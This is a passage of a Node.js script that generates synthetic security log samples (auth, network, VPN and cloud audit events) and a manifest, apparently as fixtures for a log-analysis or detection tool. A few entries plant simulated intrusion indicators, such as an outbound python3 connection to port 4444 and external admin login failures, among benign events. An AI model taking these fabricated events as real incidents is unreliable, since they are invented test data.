  </Event>`).join('\n');
const windowsXml = write('windows-system-events.xml', `<?xml version="1.0" encoding="utf-8"?>\n<Events>\n${xml}\n</Events>`);

// ---------------------------------------------------------------------------
// 5. Application and network JSON Lines log
// ---------------------------------------------------------------------------
const jsonlEvents = [
  { timestamp: '2026-12-28T02:22:10Z', hostname: 'web-01', source: 'app-gateway', username: 'svc-backup', source_ip: '10.20.1.10', destination_ip: '203.0.113.45', destination_port: 4444, source_port: 51322, event_type: 'network', action: 'connection_established', outcome: 'success', severity: 'high', process_name: '/usr/bin/python3', message: 'Outbound TCP connection established from 10.20.1.10:51322 to 203.0.113.45:4444' },
  { timestamp: '2026-12-28T03:05:12Z', hostname: 'web-01', source: 'app-gateway', username: 'svc-backup', source_ip: '10.20.1.10', destination_ip: '203.0.113.45', destination_port: 443, source_port: 51400, event_type: 'network', action: 'connection_blocked', outcome: 'failure', severity: 'low', message: 'Outbound connection to 203.0.113.45:443 blocked by egress policy' },
  { timestamp: '2026-12-28T08:20:05Z', hostname: 'web-01', source: 'app-gateway', username: 'alice', source_ip: '10.20.4.15', destination_ip: '10.20.1.20', destination_port: 5432, source_port: 54812, event_type: 'network', action: 'connection_established', outcome: 'success', severity: 'info', process_name: 'psql', message: 'Database connection from web-01 to db-01:5432' },
  { timestamp: '2026-12-28T08:25:10Z', hostname: 'web-01', source: 'app-gateway', username: 'alice', source_ip: '10.20.4.15', destination_ip: '10.20.1.20', destination_port: 5432, source_port: 54830, event_type: 'network', action: 'connection_established', outcome: 'success', severity: 'info', process_name: 'psql', message: 'Database query session opened on db-01:5432' },
  { timestamp: '2026-12-28T09:14:00Z', hostname: 'app-01', source: 'scheduler', username: 'svc-app', event_type: 'process', action: 'process_started', outcome: 'success', severity: 'info', process_name: '/usr/local/bin/report-generator', command: '/usr/local/bin/report-generator --daily --quiet', message: 'Scheduled report generation started' },
  { timestamp: '2026-12-28T09:15:30Z', hostname: 'app-01', source: 'deploy-agent', username: 'svc-deploy', event_type: 'service', action: 'service_reloaded', outcome: 'success', severity: 'info', service_name: 'app-worker', message: 'Application worker pool reloaded after configuration update' },
  { timestamp: '2026-12-28T10:02:45Z', hostname: 'web-01', source: 'app-gateway', username: 'bob', source_ip: '10.20.4.22', destination_ip: '10.20.1.10', destination_port: 443, source_port: 55102, event_type: 'network', action: 'connection_established', outcome: 'success', severity: 'info', message: 'Developer workstation connected to web frontend over HTTPS' },
  { timestamp: '2026-12-28T11:00:00Z', hostname: 'db-01', source: 'postgres', event_type: 'system', action: 'maintenance_vacuum', outcome: 'success', severity: 'info', message: 'Autovacuum completed on table events' },
  { timestamp: '2026-12-28T11:20:00Z', hostname: 'web-01', source: 'waf', source_ip: '198.51.100.201', destination_ip: '10.20.1.10', destination_port: 8080, event_type: 'network', action: 'request_blocked', outcome: 'failure', severity: 'low', message: 'WAF blocked request from 198.51.100.201 to 10.20.1.10:8080' },
  { timestamp: '2026-12-28T13:30:12Z', hostname: 'app-01', source: 'scheduler', username: 'svc-app', event_type: 'process', action: 'process_started', outcome: 'success', severity: 'info', process_name: '/usr/bin/python3', command: '/usr/bin/python3 /opt/app/cleanup.py --older-than 30d', message: 'Scheduled cleanup job started' },
  { timestamp: '2026-12-28T15:45:00Z', hostname: 'web-01', source: 'app-gateway', username: 'bob', source_ip: '10.20.4.22', destination_ip: '10.20.1.20', destination_port: 5432, source_port: 55890, event_type: 'network', action: 'connection_established', outcome: 'success', severity: 'info', message: 'Application query session opened for bob' },
  { timestamp: '2026-12-28T18:50:00Z', hostname: 'web-01', source: 'app-gateway', username: 'svc-app', source_ip: '10.20.1.10', event_type: 'authentication', action: 'login_failed', outcome: 'failure', severity: 'low', message: 'Service token refresh failed: expired token' },
  { timestamp: '2026-12-28T18:51:00Z', hostname: 'web-01', source: 'app-gateway', username: 'svc-app', source_ip: '10.20.1.10', event_type: 'authentication', action: 'login_success', outcome: 'success', severity: 'info', message: 'Service token refreshed successfully' },
  { timestamp: '2026-12-28T19:10:00Z', hostname: 'web-01', source: 'app-gateway', source_ip: '203.0.113.45', destination_ip: '10.20.1.10', destination_port: 4444, event_type: 'network', action: 'connection_blocked', outcome: 'failure', severity: 'low', message: 'Inbound connection from 203.0.113.45 to port 4444 blocked by policy' },
];
const jsonl = write('app-network.jsonl', jsonlEvents.map((e) => JSON.stringify(e)).join('\n'));

// ---------------------------------------------------------------------------
// 6. Generic key=value security log
// ---------------------------------------------------------------------------
const kv = [
  'timestamp=2026-12-28T09:05:12Z hostname=jump-01 source=vpn-gateway username=ops-admin source_ip=10.20.4.5 event_type=authentication action=login_success outcome=success severity=info message="VPN login succeeded for ops-admin with MFA push"',
  'timestamp=2026-12-28T09:15:40Z hostname=jump-01 source=vpn-gateway username=admin source_ip=10.20.4.5 event_type=authentication action=login_success outcome=success severity=info message="VPN login succeeded for admin with MFA push"',
  'timestamp=2026-12-28T09:20:05Z hostname=jump-01 source=vpn-gateway username=alice source_ip=10.20.4.15 event_type=authentication action=mfa_failed outcome=failure severity=low message="MFA challenge failed: user timeout"',
  'timestamp=2026-12-28T09:20:40Z hostname=jump-01 source=vpn-gateway username=alice source_ip=10.20.4.15 event_type=authentication action=login_success outcome=success severity=info message="VPN login succeeded for alice after MFA retry"',
  'timestamp=2026-12-28T10:05:22Z hostname=fileshare-01 source=file-audit username=bob source_ip=10.20.4.22 event_type=other action=file_accessed outcome=success severity=info message="Read access to finance share Q4-forecast.xlsx"',
  'timestamp=2026-12-28T12:30:00Z hostname=jump-01 source=vpn-gateway username=admin source_ip=203.0.113.45 event_type=authentication action=login_failed outcome=failure severity=medium message="VPN login failed for admin from untrusted external address"',
  'timestamp=2026-12-28T15:10:00Z hostname=web-01 source=waf username=- source_ip=203.0.113.45 destination_ip=10.20.1.10 destination_port=443 event_type=network action=request_blocked outcome=failure severity=low message="WAF blocked scanner-like request pattern"',
  'timestamp=2026-12-28T18:05:30Z hostname=app-01 source=deploy-bot username=svc-deploy event_type=service action=service_restarted outcome=success severity=info service_name=app-worker message="Deployment restarted app-worker"',
  'timestamp=2026-12-28T22:12:45Z hostname=jump-01 source=vpn-gateway username=admin source_ip=10.20.4.5 event_type=authentication action=login_success outcome=success severity=info message="VPN login succeeded for admin during on-call maintenance window"',
  'timestamp=2026-12-28T22:13:10Z hostname=jump-01 source=vpn-gateway username=admin source_ip=10.20.4.5 event_type=other action=mfa_verified outcome=success severity=info message="MFA verification succeeded for admin"',
  'timestamp=2026-12-28T22:14:00Z hostname=jump-01 source=deploy-bot username=svc-deploy event_type=process action=process_started outcome=success severity=info process_name=/usr/local/bin/rotate-keys command="/usr/local/bin/rotate-keys --scope tls" message="TLS key rotation started"',
];
const genericLog = write('generic-security.log', kv.join('\n'));

// ---------------------------------------------------------------------------
// 7. CSV cloud/identity audit log (includes a benign typo sequence)
// ---------------------------------------------------------------------------
const csvRows = [
  ['timestamp', 'hostname', 'source', 'username', 'source_ip', 'event_type', 'action', 'outcome', 'severity', 'message'],
  ['2026-12-28T08:15:00Z', 'portal.corp.example', 'cloud-iam', 'alice', '10.20.4.15', 'authentication', 'login_success', 'success', 'info', 'Console login succeeded for alice'],
  ['2026-12-28T08:16:10Z', 'portal.corp.example', 'cloud-iam', 'alice', '10.20.4.15', 'other', 'policy_viewed', 'success', 'info', 'Viewed IAM policy list'],
  ['2026-12-28T08:40:00Z', 'portal.corp.example', 'cloud-iam', 'bob', '10.20.4.22', 'authentication', 'login_success', 'success', 'info', 'Console login succeeded for bob'],
  ['2026-12-28T08:47:05Z', 'portal.corp.example', 'cloud-iam', 'dev', '10.20.4.22', 'authentication', 'login_failed', 'failure', 'low', 'Invalid password for dev (attempt 1)'],
  ['2026-12-28T08:48:32Z', 'portal.corp.example', 'cloud-iam', 'dev', '10.20.4.22', 'authentication', 'login_failed', 'failure', 'low', 'Invalid password for dev (attempt 2)'],
  ['2026-12-28T08:49:58Z', 'portal.corp.example', 'cloud-iam', 'dev', '10.20.4.22', 'authentication', 'login_failed', 'failure', 'low', 'Invalid password for dev (attempt 3)'],
  ['2026-12-28T08:51:10Z', 'portal.corp.example', 'cloud-iam', 'dev', '10.20.4.22', 'authentication', 'login_failed', 'failure', 'low', 'Invalid password for dev (attempt 4)'],
  ['2026-12-28T08:52:20Z', 'portal.corp.example', 'cloud-iam', 'dev', '10.20.4.22', 'authentication', 'login_failed', 'failure', 'low', 'Invalid password for dev (attempt 5)'],
  ['2026-12-28T08:53:02Z', 'portal.corp.example', 'cloud-iam', 'dev', '10.20.4.22', 'authentication', 'login_success', 'success', 'info', 'Console login succeeded for dev after correcting password'],
  ['2026-12-28T09:05:00Z', 'portal.corp.example', 'cloud-iam', 'ops-admin', '10.20.4.5', 'authentication', 'login_success', 'success', 'info', 'Console login succeeded for ops-admin'],
  ['2026-12-28T16:20:00Z', 'portal.corp.example', 'cloud-iam', 'carol', '198.51.100.88', 'authentication', 'login_failed', 'failure', 'low', 'Invalid password for carol'],
];
const csvEscape = (v) => `"${String(v).replace(/"/g, '""')}"`;
const csv = write('cloud-audit.csv', csvRows.map((r) => r.map(csvEscape).join(',')).join('\n'));

const manifest = {
  generated_at: '2026-12-30T00:00:00Z',
  reference_now: '2026-12-30T23:59:00.000Z',
  event_date: '2026-12-28',
  files: [linuxAuth, linuxSyslog, windowsJson, windowsXml, jsonl, genericLog, csv],
};
fs.writeFileSync(path.join(SAMPLES, 'manifest.json'), `${JSON.stringify(manifest, null, 2)}\n`, 'utf8');
for (const f of manifest.files) console.log(`  ${f.name.padEnd(32)} ${String(f.lines).padStart(4)} lines  ${String(f.bytes).padStart(7)} bytes`);
console.log(`Samples written to ${SAMPLES}`);
